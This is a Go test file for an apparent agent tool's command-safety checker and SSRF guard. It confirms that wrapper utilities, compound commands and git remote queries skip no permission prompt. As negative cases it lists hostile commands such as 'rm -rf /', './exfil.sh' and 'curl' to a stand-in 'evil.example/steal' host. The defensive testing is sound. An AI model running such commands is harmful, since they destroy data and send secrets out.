package toolcore

// Wrapper commands are excluded because they can execute arbitrary subcommands.

import (
	"net"
	"testing"
)

func TestSafeCommands_WrapperUtilitiesAreNotSafe(t *testing.T) {
	dangerous := []string{
		"env rm -rf ./secrets",
		"env -i ./exfil.sh",
		"nice rm -rf /",
		"nice -n 10 npm install malicious-package",
		"nohup ./exfil.sh &",
		"timeout 10 ./exfil.sh",
		"timeout -k 5 30 curl http://evil.example/steal",
		"time rm -rf /",
	}
	for _, cmd := range dangerous {
		if IsSafeReadOnlyCommand(cmd) {
			t.Errorf("IsSafeReadOnlyCommand(%q) = true, want false — a command-wrapper utility must never bypass the permission prompt for its wrapped subcommand", cmd)
		}
	}
}

// TestSafeCommands_GenuinelySafeCommandsStillFast covers ordinary read-only commands.
func TestSafeCommands_GenuinelySafeCommandsStillFast(t *testing.T) {
	safe := []string{
		"ls -la",
		"pwd",
		"printenv",
		"git status",
		"git diff HEAD~1",
		"git show stash@{0}",
		"git log HEAD@{1}",
		"git diff @{u}..HEAD",
		"whoami",
	}
	for _, cmd := range safe {
		if !IsSafeReadOnlyCommand(cmd) {
			t.Errorf("IsSafeReadOnlyCommand(%q) = false, want true — this is a genuinely read-only command that should skip the permission prompt", cmd)
		}
	}
}

// TestSafeCommands_CompoundCommandsNeverSafe covers shell control syntax.
func TestSafeCommands_CompoundCommandsNeverSafe(t *testing.T) {
	compound := []string{
		"git status && rm -rf /",
		"ls; rm -rf /",
		"git status\nrm -rf /",
	}
	for _, cmd := range compound {
		if IsSafeReadOnlyCommand(cmd) {
			t.Errorf("IsSafeReadOnlyCommand(%q) = true, want false — a compound command must always require the permission prompt", cmd)
		}
	}
}

func TestSafeCommands_GitTransportFormsAreNotSafe(t *testing.T) {
	for _, command := range []string{
		"git ls-remote origin",
		"git ls-remote helper::origin",
		"git remote show origin",
		"git remote show origin -n",
		"git remote -n show origin",
	} {
		if IsSafeReadOnlyCommand(command) {
			t.Errorf("IsSafeReadOnlyCommand(%q) = true, want false", command)
		}
	}

	for _, command := range []string{
		"git remote",
		"git remote -v",
		"git remote get-url origin",
		"git remote show -n origin",
	} {
		if !IsSafeReadOnlyCommand(command) {
			t.Errorf("IsSafeReadOnlyCommand(%q) = false, want true", command)
		}
	}
}

func TestSSRFGuardChecksIPv6TransitionAddresses(t *testing.T) {
	for _, tc := range []struct {
		address   string
		forbidden bool
	}{
		{"64:ff9b::a9fe:a9fe", true},         // NAT64 of 169.254.169.254
		{"64:ff9b::808:808", false},          // NAT64 of 8.8.8.8
		{"64:ff9b:1::808:808", true},         // local-use NAT64
		{"2002:7f00:1::1", true},             // 6to4 of 127.0.0.1
		{"2002:808:808::1", false},           // 6to4 of 8.8.8.8
		{"2001:0:a00:1::f7f7:f7f7", true},    // Teredo server 10.0.0.1
		{"2001:0:808:808::80ff:fffe", true},  // Teredo client 127.0.0.1
		{"2001:0:808:808::f7f7:f7f7", false}, // Teredo, both 8.8.8.8
	} {
		if got := IsForbiddenSSRFAddress(net.ParseIP(tc.address)); got != tc.forbidden {
			t.Errorf("IsForbiddenSSRFAddress(%s) = %v, want %v", tc.address, got, tc.forbidden)
		}
	}
}
